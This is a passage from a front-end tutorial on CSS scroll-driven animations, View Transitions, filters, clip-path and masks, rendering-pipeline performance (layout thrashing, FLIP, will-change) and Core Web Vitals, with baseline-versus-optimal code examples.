    └── ::view-transition-image-pair(album-cover)  (isolation: isolate blending container)
        ├── ::view-transition-old(album-cover)     (Static raster snapshot of outgoing thumbnail, fades 1 -> 0)
        └── ::view-transition-new(album-cover)     (Live incoming hero view, fades 0 -> 1)
```

> **Analogy** 🎞️
>
> **Picture it — film dissolve & stunt-double freeze-frame**
>
> **Scroll-driven animations** connect a flipbook directly to a hand crank (`scroll()`): stop cranking the wheel and the animation freezes on that exact frame; spin backward and it reverses smoothly. **View Transitions** snap a photograph of the outgoing room (`::view-transition-old`), rearrange all the furniture behind the curtain in zero milliseconds, and smoothly glide and cross-dissolve every matched piece of furniture (`view-transition-name`) into its new spot (`::view-transition-new`).

> **Interactive animation:** `t32-scroll-view-transitions`

```javascript
// Exact CSS `animation-timeline: view()` `cover` progress formula (0.00 -> 1.00)
function viewCoverProgress(elemTopPx, elemHeightPx, viewportHeightPx) {
    const totalTravel = viewportHeightPx + elemHeightPx;
    const traveled = viewportHeightPx - elemTopPx;
    return Number(Math.max(0, Math.min(1, traveled / totalTravel)).toFixed(2));
}

// 200px tall card scrolling upward through an 800px tall viewport:
console.log(viewCoverProgress(800, 200, 800));  // 0    (top edge just touching viewport bottom)
console.log(viewCoverProgress(300, 200, 800));  // 0.5  (dead center of viewport)
console.log(viewCoverProgress(-200, 200, 800)); // 1    (bottom edge just cleared viewport top)
```

- **Strength — Zero-JavaScript reading progress bars & scroll-linked parallax.** `animation-timeline: scroll(root)` runs smoothly at 120 fps even when the main JS thread is completely blocked!
- **Weakness — Duplicate `view-transition-name` aborts the entire transition.** Assign unique names per item (`style="view-transition-name: project-card-42"` or CSS `view-transition-name: match-element`)!

> **Tip**
>
> Modern View Transitions Level 2 introduces **`view-transition-class: card`** alongside unique `view-transition-name: card-42`! That way each of your 20 list items keeps its mandatory unique name (`card-1`..`card-20`), while **one single CSS rule** `::view-transition-group(*.card) { animation-duration: 260ms; }` styles all 20 morph animations without generating 20 CSS rules!

### Questions

1. Replace a Main-Thread JS Scroll-Progress Listener With a 6-Line Compositor `scroll(root)` Bar

```text
Scenario: A documentation reader currently runs `window.addEventListener("scroll", () => { bar.style.width = ... })` on every scroll event, triggering main-thread style + layout work.
Rewrite it as an off-main-thread GPU `scaleX` scroll-driven animation with `@supports` progressive enhancement and `prefers-reduced-motion` safety.
```

#### 1. Baseline: JS `scroll` Handler Mutating `style.width` **Main-Thread Layout on Every Scroll Tick**

Mutating `width` on scroll invalidates layout continuously while reading `documentElement.scrollHeight`.

```html
<div id="progress-js" class="progress-js"></div>
```

```css
.progress-js {
    position: fixed;
    inset: 0 auto auto 0;
    height: 3px;
    width: 0%;
    background: #2dd4bf;
}
```

#### 2. Optimal: `scaleX(0 -> 1)` Driven by `animation-timeline: scroll(root block)` **0 JS + Compositor Thread**

Fix width at `100%` once and drive `transform: scaleX()` directly from the root scroller's `0%..100%` progress!

```html
<div class="reading-progress" aria-hidden="true"></div>
<!-- Smoothly tracks 0%..100% document scroll at 120fps on the compositor thread with 0 lines of JS! -->
```

```css
@keyframes growProgress {
    from {
        transform: scaleX(0);
    }
    to {
        transform: scaleX(1);
    }
}

@supports (animation-timeline: scroll()) {
    .reading-progress {
        position: fixed;
        inset: 0 0 auto 0;
        z-index: 100;
        block-size: 3px;
        background: linear-gradient(90deg, #2dd4bf, #c084fc);
        transform-origin: inline-start;
        animation: growProgress auto linear both;
        animation-timeline: scroll(root block);
    }
}
```

> **Interactive animation:** `q32-scroll-view-morph`

2. Fix an Aborted View Transition Caused by Duplicate `view-transition-name` Across a Card Grid

```text
Scenario: A developer writes `.album-thumb { view-transition-name: album-art; }` on a grid of 12 visible album cards so clicking any card morphs into `/albums/42`'s `.album-hero { view-transition-name: album-art; }`.
Bug: Clicking any card does NOTHING (transition aborts silently with `InvalidStateError: Duplicate view-transition-name: album-art`)! Fix both the MPA `@view-transition` rule and unique/active naming.
```

#### 1. Baseline: Static Class Applying Identical `view-transition-name` to 12 Visible Cards **Transition Aborts!**

Twelve visible DOM elements share `album-art` simultaneously during snapshot capture, violating the uniqueness invariant.

```html
<a class="album-card" href="/albums/1"><img class="album-thumb-bug" src="/1.avif" width="160" height="160" alt="Album 1" /></a>
<a class="album-card" href="/albums/2"><img class="album-thumb-bug" src="/2.avif" width="160" height="160" alt="Album 2" /></a>
```

```css
.album-thumb-bug {
    view-transition-name: album-art; /* FATAL: 2+ visible elements share one name -> transition aborts! */
}
```

#### 2. Optimal: Scoped Per-ID `view-transition-name` (or Assign Only on Clicked Card) + `view-transition-class` **Seamless Shared-Element Morph**

Give each album its unique deterministic ID (`album-art-1`, `album-art-2`) matched by `/albums/1`'s hero image (or attach `album-art` dynamically only to the clicked link before navigation), and opt into cross-document transitions inside `@media (prefers-reduced-motion: no-preference)`.

```html
<!-- List page (/albums): unique deterministic name per album ID -->
<a class="album-card" href="/albums/1">
    <img class="album-thumb" style="view-transition-name: album-art-1" src="/1.avif" width="160" height="160" alt="Album 1" />
</a>
<a class="album-card" href="/albums/2">
    <img class="album-thumb" style="view-transition-name: album-art-2" src="/2.avif" width="160" height="160" alt="Album 2" />
</a>
<!-- Detail page (/albums/1) renders hero with matching style="view-transition-name: album-art-1" -->
```

```css
@media (prefers-reduced-motion: no-preference) {
    @view-transition {
        navigation: auto;
    }
}

.album-thumb {
    view-transition-class: album-art;
    border-radius: 10px;
}

::view-transition-group(*.album-art) {
    animation-duration: 280ms;
    animation-timing-function: cubic-bezier(0.22, 1, 0.36, 1);
}
```

3. Scroll-Triggered Card Reveal Using `animation-timeline: view()` + `entry` Range (Zero `IntersectionObserver`)

```text
Scenario: Fade and lift feature cards cleanly into view as they enter the bottom `25%` of the viewport (`entry 10% entry 90%`) without shipping a JavaScript `IntersectionObserver`, while guaranteeing cards remain 100% visible on browsers without `view()` or when reduced motion is enabled.
```

#### 1. Baseline: Defaulting `.card { opacity: 0 }` Waiting for JS `IntersectionObserver` **Blank Page When JS Fails!**

Setting base `opacity: 0` in CSS leaves the entire page blank if a third-party script errors before `IntersectionObserver` runs!

```html
<article class="feature-reveal-fragile">Zero-Trust Workload Identity</article>
```

```css
.feature-reveal-fragile {
    opacity: 0; /* Dangerous: stays invisible forever if JS bundle fails! */
}
```

#### 2. Optimal: Visible Base + `@supports (animation-timeline: view())` Inside `prefers-reduced-motion: no-preference` **Resilient & Zero-JS**

Gate the scroll-reveal animation strictly behind **both** `prefers-reduced-motion: no-preference` and `@supports (animation-timeline: view())`!

```html
<article class="feature-reveal">Zero-Trust Workload Identity</article>
<!-- Legacy browser / reduced-motion: immediately visible at opacity: 1 | Modern browser: smooth compositor entry -->
```

```css
@keyframes revealOnEnter {
    from {
        opacity: 0;
        translate: 0 24px;
    }
    to {
        opacity: 1;
        translate: 0 0;
    }
}

@media (prefers-reduced-motion: no-preference) {
    @supports (animation-timeline: view()) {
        .feature-reveal {
            animation: revealOnEnter auto ease-out both;
            animation-timeline: view(block);
            animation-range: entry 10% entry 85%;
        }
    }
}
```

---

<a id="33-filters-blend-modes-clipping-and-masking"></a>

## 33. Filters, `backdrop-filter`, Blend Modes, `clip-path` & CSS Masks

### Theory

- **Alpha-Aware Shape Shadow** `filter: drop-shadow(...)` <!-- great -->
- **Frosted Glass Readback** `backdrop-filter: blur(12px)` <!-- ok -->
- **Animatable Polygon Clip** `Same Vertex Count!` <!-- ok -->
- **Media Crop Without Warp** `aspect-ratio + object-fit: cover` <!-- great -->

CSS brings GPU fragment-shader effects — Gaussian blurs, alpha-contour shadows, blend modes, vector clipping polygons, alpha/luminance masks, and aspect-locked media cropping — straight to any DOM subtree.

1. **`filter` vs `backdrop-filter` vs `box-shadow`:**
   - **`box-shadow`** always traces the element's **rectangular border-box**, even if the element is a transparent PNG logo or clipped triangle!
   - **`filter: drop-shadow(0 8px 16px rgb(0 0 0 / 0.45))`** runs on the element's **composited alpha silhouette**, casting a crisp shadow directly around transparent SVG paths, PNG cutouts, or speech-bubble arrows!
   - **`backdrop-filter: blur(12px) saturate(140%)`** samples and blurs **whatever pixels already painted behind** a semi-transparent element (requiring a translucent `background: rgb(17 21 26 / 0.72)`!). Keep blur radii reasonable (`8px–16px`) and avoid stacking 15 overlapping `backdrop-filter` cards on low-end mobile GPUs, because each one requires a GPU framebuffer read-back pass every scroll frame!
2. **`clip-path` vs `mask-image`:**
   - **`clip-path` (`inset()`, `circle()`, `ellipse()`, `polygon()`, `path()`):** Hard vector cookie-cutter! Any pixel outside the polygon is **discarded AND stops receiving pointer clicks/hovers**!
     - **Animation invariant:** Two `polygon(...)` shapes interpolate smoothly in CSS **only when both states have the exact same number of `(x y)` vertices**!
   - **`mask-image` (`linear-gradient(to right, black 80%, transparent)`):** Soft per-pixel **alpha multiplication**! Smoothly fades overflowing horizontal pill-bars or hero edges into *any* background image or gradient underneath (unlike fake solid-color gradient overlays that break as soon as the page background changes theme!).
3. **`mix-blend-mode` & `aspect-ratio` + `object-fit`:**
   - `mix-blend-mode` (`multiply` drops white backgrounds; `screen` drops black backgrounds; `plus-lighter`) blends an element with layers behind it — wrap components in **`isolation: isolate`** when you want blending to stop at a specific parent card!
   - **`aspect-ratio: 16 / 9`** + **`object-fit: cover`** + **`object-position: 50% 25%`** crops arbitrary user-uploaded portraits/landscapes into uniform grid tiles with zero aspect-ratio stretching!

```text
Example 1: `box-shadow` vs `filter: drop-shadow()` vs `clip-path` Interaction

1. Rectangular box-shadow on speech bubble with ::after triangle pointer:
   Shadow ignores ::after triangle or draws an ugly seam line across the triangle base!

2. Wrapping `.bubble` in `.bubble-wrap { filter: drop-shadow(0 8px 16px rgb(0 0 0 / 0.4)); }`
   (while `.bubble` inside applies `clip-path: polygon(...)`):
   Parent wrapper casts a seamless contour shadow hugging the exact clipped speech-bubble triangle!
   (Why a wrapper? Because putting `filter` AND `clip-path` on the SAME node clips off its own drop-shadow!)
```

> **Analogy** ✂️
>
> **Picture it — scissors (`clip-path`) vs airbrush stencil (`mask-image`)**
>
> **`clip-path`** cuts paper cleanly with sharp scissors — even mouse clicks pass right through the cut-away air. **`mask-image`** sprays a feathered airbrush fade across the edge so a scrolling row of tags dissolves gently into whatever wallpaper pattern sits behind it.

> **Interactive animation:** `t33-clip-mask-filters`

```javascript
// Exact CSS `object-fit: cover` scale & symmetrical crop geometry solver
function computeObjectFitCover(imgW, imgH, boxW, boxH) {
    const scale = Math.max(boxW / imgW, boxH / imgH);
    const drawnW = Math.round(imgW * scale);
    const drawnH = Math.round(imgH * scale);
    return {
        drawnW,
        drawnH,
        cropXEachSide: (drawnW - boxW) / 2,
        cropYEachSide: (drawnH - boxH) / 2,
    };
}

// 1600x900 landscape photo fitted into a 300x300 square avatar card:
console.log(JSON.stringify(computeObjectFitCover(1600, 900, 300, 300)));
// {"drawnW":533,"drawnH":300,"cropXEachSide":116.5,"cropYEachSide":0}
```

- **Strength — `mask-image` fade edges stay 100% theme-independent.** Fading the right edge of a horizontal scroll strip via `mask-image: linear-gradient(to right, #000 calc(100% - 32px), transparent)` works over dark mode, light mode, and textured gradients without hardcoding `#0b0d10` overlay divs!
- **Weakness — Ancestor `backdrop-filter` breaks nested child `backdrop-filter`!** In browser compositors, an element with `backdrop-filter` acts as a Backdrop Root, preventing a descendant child popup from sampling the page pixels *behind* the outer glass navbar! Keep sibling Top-Layer popovers or flat sibling glass panes instead of nesting `backdrop-filter` inside `backdrop-filter`.

> **Warning**
>
> Putting `clip-path: polygon(...)` and `box-shadow` (or `filter: drop-shadow(...)`) on the **exact same element** clips away the shadow outside the polygon! Always apply `filter: drop-shadow(...)` on the **parent wrapper** and `clip-path` on the **child element**.

### Questions

1. Cast a True Contour Shadow Around a `clip-path` Chamfered Badge Without Clipping Its Own Shadow

```text
Scenario: A sci-fi status card uses `clip-path: polygon(0 0, calc(100% - 16px) 0, 100% 16px, 100% 100%, 0 100%)` to bevel its top-right corner, and needs a soft dark shadow hugging that beveled diagonal edge.
Fix the missing-shadow bug caused by putting `box-shadow` on the clipped element itself.
```

#### 1. Baseline: `box-shadow` on the `clip-path` Element **Shadow Completely Sliced Off!**

`clip-path` clips everything painted by that element — including its own `box-shadow` and `outline`!

```html
<div class="bevel-card-bug">Active Telemetry Node</div>
<!-- Rendered: beveled corner works, but 0px of shadow appears anywhere outside the card! -->
```

```css
.bevel-card-bug {
    clip-path: polygon(0 0, calc(100% - 16px) 0, 100% 16px, 100% 100%, 0 100%);
    box-shadow: 0 12px 24px rgb(0 0 0 / 0.6); /* SLICED OFF by clip-path! */
}
```

#### 2. Optimal: Parent `filter: drop-shadow(...)` Wrapping Inner `clip-path` Surface **Crisp Beveled Shadow**

The parent `.bevel-shadow-wrap` reads the composited alpha silhouette of its clipped child and renders a true beveled drop-shadow around the 45° corner!

```html
<div class="bevel-shadow-wrap">
    <div class="bevel-card">Active Telemetry Node</div>
</div>
<!-- Rendered: drop-shadow hugs the exact 45-degree beveled top-right cut! -->
```

```css
.bevel-shadow-wrap {
    filter: drop-shadow(0 10px 20px rgb(0 0 0 / 0.55));
}

.bevel-card {
    padding: 1.25rem;
    background: #171c22;
    clip-path: polygon(0 0, calc(100% - 16px) 0, 100% 16px, 100% 100%, 0 100%);
}
```

> **Interactive animation:** `q33-clip-drop-shadow`

2. Theme-Agnostic Feathered Edge Fade on a Horizontal Tag Strip (`mask-image` vs Solid Color Overlay)

```text
Scenario: A horizontally scrollable filter-pill strip sits over a multi-color hero gradient. Adding a `::after` `linear-gradient(to right, transparent, #0b0d10)` draws an ugly dark rectangle smudge over the gradient and breaks light mode! Replace it with a true alpha `mask-image`.
```

#### 1. Baseline: Hardcoded Background-Color `::after` Scrim **Draws Ugly Opaque Smudge Over Gradients**

A painted `#0b0d10` overlay only fakes transparency when the surface behind it is solid `#0b0d10`.

```html
<div class="pill-strip-smudge">
    <span>Kubernetes</span><span>eBPF</span><span>Envoy</span><span>Cilium</span>
</div>
```

```css
.pill-strip-smudge::after {
    content: "";
    position: absolute;
    inset: 0 0 0 auto;
    width: 40px;
    background: linear-gradient(to right, transparent, #0b0d10); /* Breaks on light mode & hero gradients! */
}
```

#### 2. Optimal: Alpha `mask-image` Dissolving Trailing `36px` Into True Transparency **Works Over Any Surface**

`mask-image` multiplies the element's own alpha channel from `1.0` down to `0.0` across the last `36px`, revealing whatever surface or theme color lies underneath!

```html
<div class="pill-strip">
    <span>Kubernetes</span><span>eBPF</span><span>Envoy</span><span>Cilium</span>
</div>
<!-- Trailing 36px dissolves smoothly into light mode, dark mode, or animated mesh gradients! -->
```

```css
.pill-strip {
    display: flex;
    gap: 0.5rem;
    overflow-x: auto;
    padding-inline-end: 2.25rem;
    mask-image: linear-gradient(to right, #000 calc(100% - 36px), transparent);
}
```

3. Fix Broken `clip-path: polygon()` Transition That Snaps Instantly Instead of Morphing

```text
Scenario: Transitioning `.panel` from a 3-vertex triangle `polygon(50% 0%, 100% 100%, 0% 100%)` to a 4-vertex full rectangle `polygon(0% 0%, 100% 0%, 100% 100%, 0% 100%)` snaps abruptly at `50%` duration instead of morphing smoothly! Fix the vertex topology.
```

#### 1. Baseline: Mismatched `3`-Vertex vs `4`-Vertex Polygons **Discrete Snap Fallback**

CSS cannot interpolate between a 3-point polygon and a 4-point polygon!

```html
<div class="morph-panel-snap"></div>
```

```css
.morph-panel-snap {
    clip-path: polygon(50% 0%, 100% 100%, 0% 100%); /* 3 vertices */
    transition: clip-path 300ms ease;
}
.morph-panel-snap.is-open {
    clip-path: polygon(0% 0%, 100% 0%, 100% 100%, 0% 100%); /* 4 vertices -> SNAPS! */
}
```

#### 2. Optimal: Duplicate Coincident Top Vertex (`50% 0%, 50% 0%`) so Both States Share Exact `4` Vertices **Smooth 60fps Morph**

Representing the triangle's apex as **two coincident points** `(50% 0%, 50% 0%)` gives both states `4` vertices in identical clockwise winding order so they spread apart smoothly into `(0% 0%, 100% 0%)`!

```html
<div class="morph-panel is-open"></div>
<!-- Apex (50% 0%, 50% 0%) splits smoothly outward to (0% 0%, 100% 0%) at 60-120fps! -->
```

```css
.morph-panel {
    /* 4 clockwise vertices: top-left & top-right pinched together at (50%, 0%) */
    clip-path: polygon(50% 0%, 50% 0%, 100% 100%, 0% 100%);
    transition: clip-path 300ms cubic-bezier(0.22, 1, 0.36, 1);
}

.morph-panel.is-open {
    /* Matching 4 clockwise vertices: top corners spread cleanly to 0% and 100% */
    clip-path: polygon(0% 0%, 100% 0%, 100% 100%, 0% 100%);
}
```

---

<a id="34-rendering-pipeline-reflow-repaint-and-compositor"></a>

## 34. Rendering Pipeline Internals: Reflow, Repaint, Compositor Layers & FLIP

### Theory

- **Layout Thrash Loop (N items)** `O(N^2) Forced Reflows!` <!-- bad -->
- **Batched Read-Then-Write** `1 Single Layout Pass` <!-- great -->
- **FLIP Layout Animation** `2 Reads + GPU Transform` <!-- great -->
- **`* { will-change: transform }`** `360+ MB GPU VRAM Crash!` <!-- bad -->

When an interface stutters below 60 fps, the root cause is almost always one of three pipeline mistakes: **Forced Synchronous Layout (Layout Thrashing)**, **Layout-property animation** instead of **FLIP**, or **Compositor Layer Explosion** from abusing `will-change`.

1. **Forced Synchronous Layout & Layout Thrashing:**
   - Browsers normally batch all DOM/CSS style writes and run **one single Layout pass** at the end of the frame right before Paint.
   - However, if JavaScript **writes a style** (`card.style.width = ...`) and immediately **reads a geometric layout getter** (`el.offsetWidth`, `el.offsetHeight`, `el.clientTop`, `el.scrollTop`, `el.getBoundingClientRect()`, `getComputedStyle(el).width`) on the next line, the browser *must flush pending style + layout synchronously right inside your JS function* so it doesn't return stale numbers!
   - Doing `read → write → read → write` inside a `for` loop over `N` elements triggers **`N` synchronous reflows** back-to-back (**Layout Thrashing**)! Fix: **batch all reads into an array first, then perform all writes second**!
2. **The FLIP Technique (**F**irst, **L**ast, **I**nvert, **P**lay) for 60fps Layout Transitions:**
   - How do you animate a card reordering across a CSS Grid or expanding into a detail banner when Grid track positions cannot be smoothly transitioned directly?
   - **F (First):** Read `first = el.getBoundingClientRect()` *before* mutating the DOM/class.
   - **L (Last):** Mutate the DOM/class to its final layout immediately and read `last = el.getBoundingClientRect()`.
   - **I (Invert):** Apply an instant (`transition: none`) inverse `transform` (`translate(first.x - last.x, first.y - last.y) scale(first.w / last.w, first.h / last.h)`) so the element *visually* appears back at its starting spot even though Layout is already done!
   - **P (Play):** On the next frame (or via Web Animations API `el.animate(...)`), enable `transition: transform 280ms ease` and animate `transform` back to `none` — running 100% on the **GPU compositor**! (Note: View Transitions API automates FLIP + crossfade across routes!)
3. **Compositor Layers, Implicit Promotion & `will-change` Memory Cost:**
   - Every promoted GPU texture layer consumes `width × DPR × height × DPR × 4 bytes` of uncompressed RGBA GPU memory (`400×300` CSS px at `2×` Retina = `1.83 MB` per card; `200` cards = **`366 MB` VRAM** — crashing mobile Safari tabs!).
   - Furthermore, **Implicit Promotion Overlap**: if one low `z-index: 1` element gets promoted to a GPU layer, *every normal element overlapping above it at `z-index: 2..50`* may also be forced onto separate GPU layers just to preserve stacking paint order!
   - **`will-change` Rule:** Never scatter `will-change: transform` across hundreds of resting cards; apply it sparingly on genuinely active interactive surfaces (or let active CSS animations/transitions promote and demote layers automatically).

```text
Example 1: Layout Thrashing Loop (`N` Reflows) vs Batched Read/Write (`1` Reflow)

A. THRASHING (200 iterations = 200 forced synchronous layouts = ~190ms main-thread freeze!):
   for (card of cards) {
     const w = box.offsetWidth;          // <-- FORCES synchronous Style + Layout because previous iteration dirtied DOM!
     card.style.width = (w * 0.5) + "px";// <-- Dirties Layout tree immediately!
   }

B. BATCHED (1 read + 200 writes = 1 single deferred end-of-frame layout = ~1.4ms!):
   const targetW = (box.offsetWidth * 0.5) + "px"; // Read ONCE while layout is clean
   for (card of cards) card.style.width = targetW; // Pure writes -> browser runs 1 layout at frame end!
```

> **Analogy** 📐
>
> **Picture it — measuring a room while moving walls**
>
> **Layout thrashing** is moving one brick, calling the city surveyor to re-laser-measure the entire house, moving a second brick, and calling the surveyor back 200 times in one afternoon. **FLIP** moves the furniture to its final spot once, snaps one "before" and one "after" measurement, and glides a lightweight hologram across the gap on overhead rails.

> **Interactive animation:** `t34-flip-and-thrashing`

```javascript
// Exact FLIP (First, Last, Invert, Play) delta solver & Retina GPU layer VRAM calculator
function computeFlipInvert(firstRect, lastRect) {
    return {
        dx: firstRect.x - lastRect.x,
        dy: firstRect.y - lastRect.y,
        sx: Number((firstRect.w / lastRect.w).toFixed(2)),
        sy: Number((firstRect.h / lastRect.h).toFixed(2)),
    };
}

function estimateLayerVramMB(wCss, hCss, dpr, layerCount) {
    const bytes = wCss * dpr * (hCss * dpr) * 4 * layerCount;
    return Number((bytes / (1024 * 1024)).toFixed(2));
}

console.log(JSON.stringify(computeFlipInvert({ x: 20, y: 40, w: 120, h: 80 }, { x: 220, y: 180, w: 240, h: 160 })));
// {"dx":-200,"dy":-140,"sx":0.5,"sy":0.5}
console.log(estimateLayerVramMB(400, 300, 2, 200));
// 366.21
```

- **Strength — FLIP + Web Animations API (`el.animate`) turns un-animatable Grid/Flex reorders into locked 120 fps GPU transforms.** Only 2 layout measurements happen at `t = 0ms`, and `0` reflows occur during the `280ms` motion!
- **Weakness — Scaling text cards via FLIP `scale(sx, sy)` distorts border radii and font aspect ratios if `sx ≠ sy`.** Use FLIP `translate(dx, dy)` for same-size list/grid card shuffling, and View Transitions (`startViewTransition`) when aspect ratios morph dramatically!

> **Warning**
>
> Never ship `* { will-change: transform, opacity; }` in production! Besides exhausting mobile GPU VRAM and causing white-screen tab crashes on iOS, permanent `will-change: transform` turns **every element on the page into a Stacking Context and `position: fixed` trap** simultaneously!

### Questions

1. Eliminate `180ms` Main-Thread Freeze Caused by Interleaved DOM Reads and Writes (Layout Thrashing)

```text
Scenario: A Masonry-like equalizer function loops over 150 `.row-pair` elements, measuring `row.firstElementChild.offsetHeight` and writing `row.lastElementChild.style.minHeight = h + "px"` inside the same loop!
DevTools Performance flamechart shows 150 purple **"Forced reflow"** warning triangles totaling `180ms`. Refactor to batch reads before writes (and note the pure-CSS Grid replacement!).
```

#### 1. Baseline: Interleaved Read-Write Loop **150 Forced Synchronous Reflows**

Writing `.style.minHeight` on iteration `i` invalidates layout so reading `.offsetHeight` on iteration `i + 1` forces an immediate synchronous reflow every single iteration!

```javascript
// Anti-pattern simulation: tracks how many synchronous layout flushes occur
function simulateInterleavedLoop(heights) {
    let layoutDirty = false;
    let forcedReflowCount = 0;
    for (let i = 0; i < heights.length; i++) {
        // READ geometric property while layout is dirty -> FORCED REFLOW!
        if (layoutDirty) {
            forcedReflowCount++;
            layoutDirty = false;
        }
        const h = heights[i];
        // WRITE geometric style -> dirties layout for next iteration!
        if (h > 0) layoutDirty = true;
    }
    return forcedReflowCount;
}

console.log(simulateInterleavedLoop([48, 64, 52, 80, 44])); // 4 (N - 1 forced synchronous reflows!)
```

#### 2. Optimal: Two-Phase Batched Read Pass → Batched Write Pass (or Zero-JS CSS Grid Row Stretch!) **0 Forced Reflows**

Read all 150 heights in Phase 1 while layout is clean (`0` forced reflows!), then write all 150 styles in Phase 2 so the browser batches them into `1` normal end-of-frame layout pass — or delete the JS completely by putting paired cells in one CSS Grid row!

```css
/* Best solution of all: native CSS Grid stretches sibling cells in the same row with ZERO JS! */
.row-pair {
    display: grid;
    grid-template-columns: repeat(2, minmax(0, 1fr));
    align-items: stretch;
}
```

```javascript
// When JS DOM measurement IS required: strict Read-All -> Write-All separation
function simulateBatchedPasses(heights) {
    let layoutDirty = false;
    let forcedReflowCount = 0;

    // Phase 1: READ ALL while layout is clean
    const measured = heights.map((h) => {
        if (layoutDirty) forcedReflowCount++;
        return h;
    });

    // Phase 2: WRITE ALL without any interleaved geometric reads
    const styles = measured.map((h) => {
        layoutDirty = true;
        return `${h}px`;
    });

    return { forcedReflowCount, count: styles.length };
}

console.log(JSON.stringify(simulateBatchedPasses([48, 64, 52, 80, 44])));
// {"forcedReflowCount":0,"count":5}
```

> **Interactive animation:** `q34-layout-thrash-flip`

2. Animate a Task Card Moving Between Kanban Columns Using Pure-Compositor FLIP

```text
Scenario: When a user clicks `"Move to Done"`, `doneList.append(taskCard)` teleports the DOM node instantaneously from `(x: 24, y: 120)` to `(x: 364, y: 80)`. Implement the exact FLIP (`First -> Last -> Invert -> Play`) calculation to glide the card smoothly across columns on the GPU compositor with zero mid-flight reflows.
```

#### 1. Baseline: Instant DOM `.append()` Teleportation **Jarring Eye-Tracking Jump**

Users lose spatial context when an item disappears from Column 1 and materializes instantaneously in Column 3.

```javascript
const first = { x: 24, y: 120 };
const last = { x: 364, y: 80 };
console.log(`Instant jump distance: ${Math.hypot(last.x - first.x, last.y - first.y).toFixed(1)}px`);
// Instant jump distance: 342.3px
```

#### 2. Optimal: FLIP Delta + Web Animations API `translate` Keyframes **2 Reads + 120fps Compositor Glide**

Measure `first`, mutate DOM once, measure `last`, and play a compositor-only WAAPI keyframe from `translate(dx, dy)` to `translate(0, 0)`.

```css
.kanban-card {
    padding: 12px;
    border-radius: 8px;
    background: #171c22;
}
```

```javascript
function buildFlipKeyframes(firstRect, lastRect) {
    const dx = firstRect.x - lastRect.x;
    const dy = firstRect.y - lastRect.y;
    // Keyframe 0 places the already-moved card visually back at First; Keyframe 1 glides to Last (0, 0)!
    return [
        { transform: `translate(${dx}px, ${dy}px)` },
        { transform: "translate(0px, 0px)" },
    ];
}

console.log(JSON.stringify(buildFlipKeyframes({ x: 24, y: 120 }, { x: 364, y: 80 })));
// [{"transform":"translate(-340px, 40px)"},{"transform":"translate(0px, 0px)"}]
```

3. Fix Mobile Safari GPU Tab Crash Caused by `will-change` Over-Promotion & Implicit Overlap Layers

```text
Scenario: A photo feed sets `.photo-card { will-change: transform, opacity; }` across 300 high-DPR cards, and puts a permanent `z-index: 1` animated background orb behind the entire feed (forcing implicit promotion of every overlapping card above it!).
Reduce resting GPU VRAM consumption by 98% without losing smooth interaction.
```

#### 1. Baseline: Resting `will-change` on 300 Cards + Low-Z Animated Backdrop Under Unisolated Feed **Hundreds of MB VRAM**

300 resting promoted textures exhaust mobile tile memory, and an animated layer at `z-index: 1` forces overlapping higher-Z elements into promoted layers too!

```html
<div class="bg-orb-bug"></div>
<div class="photo-feed-bug">
    <article class="photo-card-bug">Card 1..300</article>
</div>
```

```css
.photo-card-bug {
    will-change: transform, opacity; /* Allocates dedicated GPU bitmap even while untouched! */
}
```

#### 2. Optimal: Remove Resting `will-change` + Isolate Feed Above Animated Background (`z-index` + `isolation: isolate`) **98% Lower VRAM**

Remove resting `will-change` (modern browsers auto-promote during active transitions and reclaim VRAM afterward!) and wrap the feed in one `position: relative; z-index: 2; isolation: isolate` container above the `z-index: 1` orb.

```html
<div class="bg-orb" aria-hidden="true"></div>
<div class="photo-feed">
    <article class="photo-card">Card 1..300</article>
</div>
<!-- Resting promoted card layers: 0; active hovered/dragged card promotes transiently on demand -->
```

```css
.bg-orb {
    position: fixed;
    z-index: 1;
    pointer-events: none;
}

.photo-feed {
    position: relative;
    z-index: 2;
    isolation: isolate;
}

.photo-card {
    transition: transform 180ms cubic-bezier(0.22, 1, 0.36, 1);
}

.photo-card:hover {
    transform: translateY(-3px);
}
```

---

<a id="35-css-containment-and-core-web-vitals"></a>

## 35. CSS Containment (`contain`), `content-visibility` & Core Web Vitals (CLS, LCP, INP)

### Theory

- **Good LCP Target** `<= 2.5 s` <!-- great -->
- **Good CLS Target** `<= 0.10` <!-- great -->
- **Good INP Target** `<= 200 ms` <!-- great -->
- **Off-Screen Render Skip** `content-visibility: auto` <!-- great -->

Every CSS architectural decision shows up directly in Google's three **Core Web Vitals** field metrics: **Largest Contentful Paint (LCP)**, **Cumulative Layout Shift (CLS)**, and **Interaction to Next Paint (INP)**.

1. **CSS Containment (`contain: size | layout | style | paint | content | strict`):**
   - Tells the browser engine that a subtree is **independent of the rest of the document**:
     - `contain: layout` guarantees nothing inside the box affects external box positions (so mutating an internal badge only re-lays out that one card, not all 5,000 DOM nodes on the page — directly speeding up **INP**!).
     - `contain: paint` guarantees descendants never paint outside the box's bounds (allowing the engine to skip painting off-screen cards completely!).
     - `contain: content` = `layout paint style` (safe for variable-height cards; avoids `size` collapse!).
2. **`content-visibility: auto` + `contain-intrinsic-size: auto 360px`:**
   - Setting `content-visibility: auto` on heavy below-the-fold sections (long documentation chapters, comment threads, 200-row log cards) tells the browser to **completely skip Style, Layout, and Paint** for off-screen sections until the user scrolls near them — often cutting initial render time on huge pages from `420ms` down to `45ms`!
   - Pair it with **`contain-intrinsic-size: auto 360px`**: `360px` provides an estimated placeholder height while unrendered (so the scrollbar thumb doesn't jump wildly), and the **`auto`** keyword tells the browser to **remember the real measured height** once scrolled past so scrolling back up causes **zero scrollbar or CLS jump**!
   - Unlike `display: none` virtualization, `content-visibility: auto` keeps off-screen text **100% searchable by browser `Cmd/Ctrl + F` Find-in-Page and accessible to screen readers**!
3. **Eliminating HTML/CSS Bottlenecks Across LCP, CLS, and INP:**
   - **LCP Killers in CSS:** Chained **`@import url("...")`** inside CSS files (forces a sequential network waterfall instead of parallel `<link rel="stylesheet">` downloads!), lazy-loaded hero images, and CSS `background-image: url(hero.avif)` discovered late only *after* CSSOM + Render Tree build (prefer `<img fetchpriority="high">` in HTML so the browser's **Preload Scanner** starts downloading the hero image on millisecond 1!).
   - **CLS (`impactFraction × distanceFraction`) Killers in HTML/CSS:** Images/ads/embeds without `width`/`height` or `aspect-ratio`, late-injected top promo banners pushing `<main>` down, and web-font swaps with mismatched metrics (tamed via **`size-adjust`** / **`ascent-override`** on fallback `@font-face`!).
   - **INP Killers in CSS:** Giant universal invalidations on click (toggling a class on `<body>` paired with complex `* .foo ~ .bar` selectors across a 15,000-node uncontained DOM!).

```text
